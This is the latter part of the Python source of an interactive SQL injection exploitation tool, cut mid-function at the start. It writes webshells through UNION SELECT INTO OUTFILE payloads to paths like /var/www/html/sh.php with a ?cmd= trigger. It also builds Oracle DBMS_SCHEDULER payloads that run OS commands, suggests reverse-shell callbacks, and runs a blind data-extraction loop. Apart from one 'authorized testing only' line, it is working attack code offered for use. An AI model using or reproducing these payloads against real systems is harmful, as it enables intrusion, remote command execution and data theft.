             "NULL = file ops DISABLED. The blind length can't tell them apart - confirm "
             "with the raw value of @@secure_file_priv.")
    else:
        good(f"secure_file_priv = {sfp!r} -> OUTFILE writes are limited to that directory.")
    if filp != "YES":
        warn("No grantee appears to hold FILE -> INTO OUTFILE will probably be denied.")
    else:
        good("FILE privilege is granted somewhere (confirm it's YOUR user).")

    print(f"\n{YELLOW}Note:{RESET} INTO OUTFILE must ride a {BOLD}UNION SELECT{RESET} - a blind "
          f"boolean/time oracle can't add it. Generating a payload for your UNION point:")
    path  = ask_str("target file path (required, no default; e.g. /var/www/html/sh.php)")
    while not path.strip():
        warn("a target file path is required - OUTFILE to '' writes nothing.")
        path = ask_str("target file path (required, no default; e.g. /var/www/html/sh.php)")
    shell = ask_str("file contents (webshell)", rce["webshell"])
    hexed = "0x" + shell.encode().hex()
    ncols = ask_str("number of columns in your UNION (blank = auto-detect via ORDER BY)", "")
    if not ncols.isdigit():
        info("Auto-detecting UNION column count (ORDER BY probe) ... (Ctrl-C to skip)")
        try:
            det = _detect_union_cols(cfg)
        except KeyboardInterrupt:
            det = None
        if det:
            good(f"Detected {BOLD}{det}{RESET} columns.")
            ncols = str(det)
        else:
            warn("Could not auto-detect (noisy response or non-'...-- - context).")
            ncols = ask_str("enter number of columns manually (blank = risky 1-col payload)", "")
    mark  = ask_str("1-based column position to hold the payload", "1")
    if ncols.isdigit():
        n = int(ncols)
        parts = ["NULL"] * n
        idx = int(mark) - 1 if mark.isdigit() and 1 <= int(mark) <= n else 0
        parts[idx] = hexed
        cols = ",".join(parts)
    else:
        warn("No column count given -> emitting a SINGLE-column UNION. This only works "
             "if the target query returns exactly 1 column; otherwise it will fail with a "
             "column-count mismatch and write nothing.")
        cols = hexed
    payload = f"' UNION SELECT {cols} INTO OUTFILE '{path}'-- -"
    print(f"\n{GREEN}{BOLD}Fire this at your UNION injection point:{RESET}")
    print(f"  {BOLD}{payload}{RESET}")
    print(f"{DIM}webshell: {shell}  (hex-encoded above to dodge quotes){RESET}")
    print(f"{DIM}then browse to the file and pass ?cmd=whoami{RESET}")

def _rce_oracle_advisory(cfg, findings):
    """oracle: no clean blind/stacked OS-exec primitive - report privs and GENERATE
    a PL/SQL payload to fire where PL/SQL runs (a stacked point or injectable proc)."""
    dba = findings.get("DBA", "").strip().upper()
    cj  = findings.get("CREATE JOB priv", "").strip().upper()
    print()
    (good if dba == "YES" else warn)(f"DBA role: {dba or '?'}")
    (good if cj == "YES" else warn)(f"CREATE JOB / CREATE ANY JOB: {cj or '?'}")
    print(f"\n{YELLOW}Note:{RESET} Oracle has no clean blind/stacked OS-exec primitive. The usual paths\n"
          f"need a {BOLD}PL/SQL block{RESET} (an anonymous block at a stacked point, or an injectable\n"
          f"SYS-owned procedure) - a boolean/time oracle can't add one. Generating a payload:")
    cmd = ask_str("OS command for the generated job", "/bin/bash -c 'id>/tmp/o'")
    jp = cmd.replace("'", "''")  # double single-quotes for the PL/SQL literal
    block = ("BEGIN DBMS_SCHEDULER.CREATE_JOB(job_name=>'rx',job_type=>'EXECUTABLE',"
             f"job_action=>'{jp}',enabled=>TRUE); END;")
    print(f"\n{GREEN}{BOLD}DBMS_SCHEDULER job (needs CREATE JOB, 11g+):{RESET}")
    print(f"  {BOLD}{block}{RESET}")
    print(f"{DIM}Blind context: no output is returned - run a command that calls back to you\n"
          f"  (reverse shell) or writes a file/host you can observe.{RESET}")
    print(f"\n{DIM}Other paths: Java stored proc (DBMS_JAVA, needs JAVASYSPRIV), UTL_HTTP / UTL_TCP\n"
          f"  for SSRF/exfil, or abusing an injectable SYS-owned PL/SQL package.{RESET}")

def quick_cap(cfg):
    """Cheap one-shot probe after calibration: is the RCE primitive available?
    Runs only the single short capability query (Ctrl-C to skip)."""
    dbms = cfg["dbms"];  rce = DBMS[dbms]["rce"];  prim = rce["primitive"]
    if rce["kind"] in ("stacked", "advisory"):
        label = rce["cap_label"]
        expr  = dict(rce["priv_checks"])[label]
    else:  # outfile -> the cheap FILE-priv YES/NO (skip the long path string)
        label, expr = rce["priv_checks"][1]
    info(f"Quick RCE capability probe: {BOLD}{prim}{RESET} ({label}) ... {DIM}(Ctrl-C to skip){RESET}")
    try:
        val = extract(cfg, expr, maxlen=8)
    except KeyboardInterrupt:
        warn("probe skipped.\n");  return
    except Exception as e:
        warn(f"probe failed ({e}); type 'pwn' to check manually.\n");  return
    avail = rce["cap_ok"]({label: val}) if rce["kind"] in ("stacked", "advisory") \
            else val.strip().upper() == "YES"
    if avail:
        win(f"{prim} looks AVAILABLE here ({label}={val!r}) -> type {BOLD}pwn{RESET} to escalate.")
    else:
        info(f"{prim} not available ({label}={val!r}); data extraction still works.")
    print()

def do_rce(cfg):
    dbms = cfg["dbms"];  rce = DBMS[dbms]["rce"]
    print(f"\n{YELLOW}{BOLD}== RCE / escalation ({rce['primitive']}) =={RESET}")
    warn("Authorized testing only. This can EXECUTE commands / WRITE files on the target.")
    if not ask_yn("run privilege checks now?", True):
        return
    findings = check_privs(cfg)
    if rce["kind"] == "outfile":
        _rce_outfile(cfg, findings)
    elif rce["kind"] == "advisory":
        _rce_oracle_advisory(cfg, findings)
    else:
        _rce_stacked(cfg, findings)


def main():
    cfg = wizard()
    if cfg.get("mode") == "reflected":
        ok = setup_reflected(cfg)
    else:
        ok = calibrate(cfg)  # advisory; you may continue anyway
    if ok:
        quick_cap(cfg)   # auto one-shot: is RCE available here?
    d = DBMS[cfg["dbms"]]
    print(f"{BOLD}Extraction loop.{RESET} Enter a SQL expression (a SELECT returning one value),")
    print(f"or {CYAN}p{RESET}=presets, {CYAN}r{RESET}=recalibrate, "
          f"{CYAN}pwn{RESET}=RCE/escalation ({DBMS[cfg['dbms']]['rce']['primitive']}), {CYAN}q{RESET}=quit.")
    print(f"{DIM}Tip: wrap multi-row data with string_agg/GROUP_CONCAT so it returns ONE value.{RESET}\n")
    while True:
        choice = input(f"{MAG}{BOLD}expr>{RESET} ").strip()
        if choice.lower() in ("q", "quit", "exit"):
            break
        if choice.lower() == "r":
            setup_reflected(cfg) if cfg.get("mode") == "reflected" else calibrate(cfg)
            continue
        if choice.lower() == "pwn":
            do_rce(cfg)
            continue
        if choice.lower() == "p":
            name = ask_choice("preset", d["presets"].keys())
            expr = d["presets"][name]
            if "T'" in expr or "='T'" in expr or expr.rstrip().endswith("'T'"):
                tbl = ask_str("  table name")
                expr = expr.replace("'T'", f"'{tbl}'")
            print(f"  {DIM}using: {expr}{RESET}")
        elif not choice:
            continue
        else:
            expr = choice
        ml = "0" if cfg.get("mode") == "reflected" else ask_str("  max length to probe", "256")
        try:
            result = extract(cfg, expr, maxlen=int(ml))
            print(f"\n{GREEN}{BOLD}\u250c\u2500 RESULT \u2500\u2500\u2500{RESET}")
            print(f"{GREEN}{BOLD}\u2502{RESET} {BOLD}{result}{RESET}")
            print(f"{GREEN}{BOLD}\u2514\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500{RESET}\n")
        except KeyboardInterrupt:
            warn("aborted this extraction\n")
        except Exception as e:
            bad(f"error: {e}\n")


if __name__ == "__main__":
    try:
        main()
    except (KeyboardInterrupt, EOFError):
        print("\nbye.")
